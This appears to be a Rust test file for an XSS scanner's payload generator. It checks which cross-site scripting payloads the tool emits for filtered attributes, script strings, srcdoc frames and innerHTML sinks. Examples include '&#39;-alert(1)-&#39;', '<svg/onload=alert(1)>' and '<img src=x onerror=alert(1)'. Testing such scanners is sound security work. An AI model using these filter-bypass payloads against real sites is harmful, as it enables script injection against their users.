use super::*;
use crate::target_parser::parse_target;
use axum::{Router, extract::Query, response::Html, routing::get};
use std::collections::HashMap;

/// A quote as `filter` writes it; `<` and `>` never come through.
type Filter = fn(char) -> String;

fn removed(c: char) -> String {
    match c {
        '\'' | '"' | '<' | '>' => String::new(),
        c => c.to_string(),
    }
}

fn slashed(c: char) -> String {
    match c {
        '\'' | '"' | '\\' => format!("\\{c}"),
        c => removed(c),
    }
}

/// What [`payloads`] gives for the probe in the place of each `{}` in `page`.
fn observed(page: &str, filter: Filter) -> Vec<String> {
    let probe: String = SPECIAL_PROBE_CHARS.iter().map(|&c| filter(c)).collect();
    let (open, close) = (markers::open_marker(), markers::close_marker());
    let page = page.replace("{}", &format!("{open}{probe}{close}"));
    let mut fingerprint = FilterFingerprint::from_segment(&probe, SPECIAL_PROBE_CHARS);
    if probe.contains("\\'") && !probe.contains("\\\\") {
        fingerprint.demote(&['\'', '"'], true);
    }
    let param = Param {
        injection_context: Some(detect_injection_context(&page)),
        js_breakout: detect_js_breakout(&page),
        filter: Some(fingerprint),
        ..Param::new("q", "1", Location::Query)
    };
    payloads(&param, &page, &page)
}

#[test]
fn an_attribute_decodes_what_the_filter_does_not_know() {
    let handler = "<a onclick=\"go('{}')\">x</a>";
    let reference = ["&#39;-alert(1)-&#39;"];
    assert_eq!(observed(handler, removed), reference);
    assert_eq!(observed(handler, slashed), reference);
    assert_eq!(
        observed("<a href=\"javascript:go('{}')\">x</a>", removed),
        ["&#39;-alert(1)-&#39;", "%27-alert(1)-%27"]
    );
    assert_eq!(
        observed("<a onclick='go(\"{}\")'>x</a>", removed),
        ["&#34;-alert(1)-&#34;"]
    );
    let without_calls = |c| {
        if "()".contains(c) {
            String::new()
        } else {
            removed(c)
        }
    };
    assert_eq!(observed(handler, without_calls), ["&#39;-alert`1`-&#39;"]);
    // A copy in a script comes first, where the reference is of no use.
    let both = format!("<script>var q='{{}}';</script>{handler}");
    assert_eq!(observed(&both, removed), reference);
    // Nothing to work around, or nothing that decodes.
    assert!(observed(handler, |c| c.to_string()).is_empty());
    assert!(observed(handler, |c| format!("&#{};", c as u32)).is_empty());
    assert!(observed("<script>go('{}')</script>", removed).is_empty());
}

/// WordPress widgets with a setting for the heading's tag, printed with `esc_html`.
#[test]
fn each_handler_gets_a_payload_for_its_own_quote() {
    let two = "<a onclick=\"go('{}')\">x</a><a onclick='go(\"{}\")'>x</a>";
    assert_eq!(
        observed(two, removed),
        ["&#39;-alert(1)-&#39;", "&#34;-alert(1)-&#34;"]
    );
    // The value is in the text first.
    assert_eq!(
        observed("<p>{}</p><a onclick=\"go('{}')\">x</a>", removed),
        ["&#39;-alert(1)-&#39;"]
    );
    assert_eq!(observed("<p>{}</p>", removed), [""; 0]);
}

/// Checked in a browser: `go('\\'-alert(1))//')`.
#[test]
fn a_quote_that_is_escaped_alone_needs_a_backslash() {
    let alone = |c| match c {
        '\'' => "\\&#39;".to_string(),
        c => removed(c),
    };
    let handler = "<a onclick=\"go({q:'{}'})\">x</a>";
    assert_eq!(observed(handler, alone), ["\\'-alert(1)})//"]);
    let both = |c| match c {
        '"' => "\\&quot;".to_string(),
        '\'' => "\\&#39;".to_string(),
        c => removed(c),
    };
    let handler = "<a onclick='go(\"{}\")'>x</a>";
    let payloads = observed(handler, both);
    assert_eq!(payloads[0], "\\\"-alert(1))//");
}

#[test]
fn a_value_that_names_an_element_brings_its_attributes() {
    let entity = |c| format!("&#{};", c as u32);
    for page in ["<{} class=\"title\">Hi</{}>", "<h{}>Hi</h{}>"] {
        let payloads = observed(page, entity);
        assert!(payloads.len() > 3, "{payloads:?}");
        for payload in &payloads {
            assert!(!payload.contains(['<', '>', '"', '\'']), "{payload}");
        }
    }
    let without_calls = observed("<{}>", |c| match c {
        '(' | ')' | '`' => String::new(),
        c => c.to_string(),
    });
    assert!(without_calls[0].contains("onerror=&#97;"));
    assert!(observed("<p>{}</p>", entity).is_empty());
}

#[test]
fn a_srcdoc_gets_references_for_what_the_filter_takes() {
    let frame = "<iframe srcdoc=\"<p>{}</p>\"></iframe>";
    let payloads = observed(frame, removed);
    assert!(payloads[0].starts_with("&lt;svg onload=alert(1) class=dlx"));
    // Escaped once is what the browser undoes.
    assert!(observed(frame, |c| format!("&#{};", c as u32)).is_empty());
    assert!(observed(frame, |c| c.to_string()).is_empty());
    assert!(observed("<iframe src=\"{}\"></iframe>", removed).is_empty());
}

/// The filter wants no special character at all, and the page of a plain value shows
/// where it goes.
#[test]
fn a_refused_probe_leaves_the_page_of_a_harmless_value() {
    let param = Param::new("q", "1", Location::Query);
    let value = markers::bracketed_marker();
    let tag = payloads(&param, "", &format!("<{value}>Hi</{value}>"));
    assert!(tag[0].starts_with("img src=x"), "{tag:?}");
    let frame = payloads(&param, "", &format!("<iframe srcdoc='{value}'>"));
    assert!(frame[0].starts_with("&lt;svg"), "{frame:?}");
}

/// The answer to the probe is an error page then, and the characters are asked
/// for one by one.
#[test]
fn a_refused_quote_is_written_as_a_reference() {
    let sent = |refused: &[char]| {
        let known = SPECIAL_PROBE_CHARS.iter().copied();
        let param = Param {
            injection_context: Some(InjectionContext::Javascript(Some(
                DelimiterType::SingleQuote,
            ))),
            valid_specials: Some(known.filter(|c| !refused.contains(c)).collect()),
            invalid_specials: Some(refused.to_vec()),
            ..Param::new("q", "1", Location::Query)
        };
        payloads(&param, "<p>Bad request</p>", "")
    };
    assert_eq!(
        sent(&['\'', '"', '<', '>']),
        ["&#39;-alert(1)-&#39;", "%27-alert(1)-%27"]
    );
    assert!(sent(&['<', '>']).is_empty());
}

#[test]
fn a_backslash_makes_the_second_copy_on_a_line_code() {
    let script = |code: &str, filter| observed(&format!("<script>{code}</script>"), filter);
    let plain = [";alert(1)//\\"];
    assert_eq!(script("var a='{}', b='{}';", removed), plain);
    assert_eq!(script("var a='{}';var b='{}';\nvar c='{}'", removed), plain);
    assert_eq!(script("f({a:'{}',b:'{}'});", removed), ["});alert(1)//\\"]);
    for code in [
        "var a='{}';",
        "var a='{}';\nvar b='{}';",
        "var a='{}', x='y', b='{}';",
        "var a='{}.', b='{}';",
        "var a='{}', b=\"{}\";",
    ] {
        assert!(script(code, removed).is_empty(), "{code}");
    }
    assert!(script("var a='{}', b='{}';", slashed).is_empty());
    let no_semicolon = |c| if c == ';' { String::new() } else { removed(c) };
    assert!(script("var a='{}', b='{}';", no_semicolon).is_empty());
}

#[test]
fn a_checked_value_gets_what_the_check_lets_through() {
    use crate::encoding::pipeline::{EncodingPipeline, EncodingStep};
    let sent = |context, prefix: &str| {
        let step = EncodingStep::Splice {
            prefix: prefix.to_string(),
            suffix: String::new(),
        };
        let param = Param {
            injection_context: Some(context),
            pre_encoding_pipeline: Some(EncodingPipeline::new(vec![step])),
            ..Param::new("q", "1", Location::Query)
        };
        payloads(&param, "", "").into_iter().next()
    };
    let url = || InjectionContext::AttributeUrl(Some(DelimiterType::DoubleQuote));
    let first = |payload: &str| Some(payload.to_string());
    assert_eq!(
        sent(InjectionContext::Html(None), "12"),
        first("<svg/onload=alert(1)>")
    );
    assert_eq!(sent(url(), ""), first("javascript:alert(1)//"));
    assert_eq!(
        sent(url(), "javascript://h.test/%250a"),
        first("alert(1)//")
    );
    assert_eq!(sent(url(), "http://h.test/"), None);
}

/// Serves `page` with the filtered value of each parameter for `{name}`.
async fn found(page: &'static str) -> Vec<Param> {
    let app = Router::new().route(
        "/",
        get(
            move |Query(map): Query<HashMap<String, String>>| async move {
                let mut out = page.to_string();
                for name in ["a", "b"] {
                    let value: String = map[name].chars().map(removed).collect();
                    out = out.replace(&format!("{{{name}}}"), &value);
                }
                Html(out)
            },
        ),
    );
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move { axum::serve(listener, app).await.unwrap() });
    let mut target = parse_target(&format!("http://{addr}/?a=1&b=2")).unwrap();
    target.workers = 2;
    let args = crate::cmd::scan::ScanArgs {
        skip_mining: true,
        silence: true,
        ..Default::default()
    };
    analyze_parameters(&mut target, &EngineOptions::from(&args), None).await;
    target.reflection_params
}

#[tokio::test]
async fn a_backslash_in_one_parameter_frees_the_next() {
    let pairs = |params: &[Param]| -> Vec<(String, String, String)> {
        let paired = params.iter().filter_map(|p| {
            // The rest of the payloads go without the changed parameter.
            assert!(p.form_action_url.is_none() && p.form_fields.is_none());
            let (query, payload) = p.paired_payload.clone()?;
            Some((p.name.clone(), query, payload))
        });
        paired.collect()
    };
    let one = found("<html><script>f('{a}', '{b}');</script></html>").await;
    assert_eq!(
        pairs(&one),
        [("b".into(), "a=1%5C&b=2".into(), ");alert(1)//".into())]
    );
    let two = found("<html><script>f('{a}',\n'{b}');</script></html>").await;
    assert_eq!(pairs(&two), []);
}

/// A script writes the string as markup, where what the server escaped for it is undone.
#[test]
fn a_string_that_a_script_writes_as_markup_gets_an_element() {
    let first = |page: &str, value: &str| {
        let value = format!(
            "{}{value}{}",
            markers::open_marker(),
            markers::close_marker()
        );
        let page = page.replace('@', &value);
        let param = Param::new("q", "a", Location::Query).with_reflection_analysis(&page);
        written_string_payload(&param, &page)
    };
    let inner = r#"<div id=o></div><script>var q="@";o.innerHTML=q</script>"#;
    let jquery = "<script src=/jquery.js></script><script>var q='@';$('#o').html('<i>'+q)</script>";
    let other = r#"<script>var S={"q":"@"}</script><p>x</p><script>o.outerHTML=S.q</script>"#;
    for page in [inner, jquery, other] {
        for value in ["\\u003c\\u003e=()", "\\x3C\\x3e=()", "<>=()\\/"] {
            let payload = first(page, value).unwrap_or_default();
            assert!(
                payload.starts_with("<img src=x onerror=alert(1) "),
                "{page} {value}"
            );
        }
        assert!(
            first(page, "\\u003c\\u003e=`")
                .unwrap()
                .contains("alert`1`")
        );
        // An end tag of the script leads out, or nothing of a tag is left.
        for value in ["<>=()/", "&lt;&gt;=()", "\\u003c=()", "()"] {
            assert_eq!(first(page, value), None, "{page} {value}");
        }
    }
    let text = r#"<div id=o></div><script>var q="@";o.textContent=q</script>"#;
    assert_eq!(first(text, "\\u003c\\u003e=()"), None);
    assert_eq!(
        first(
            "<p>@</p><script>o.innerHTML='a'</script>",
            "\\u003c\\u003e=()"
        ),
        None
    );
}
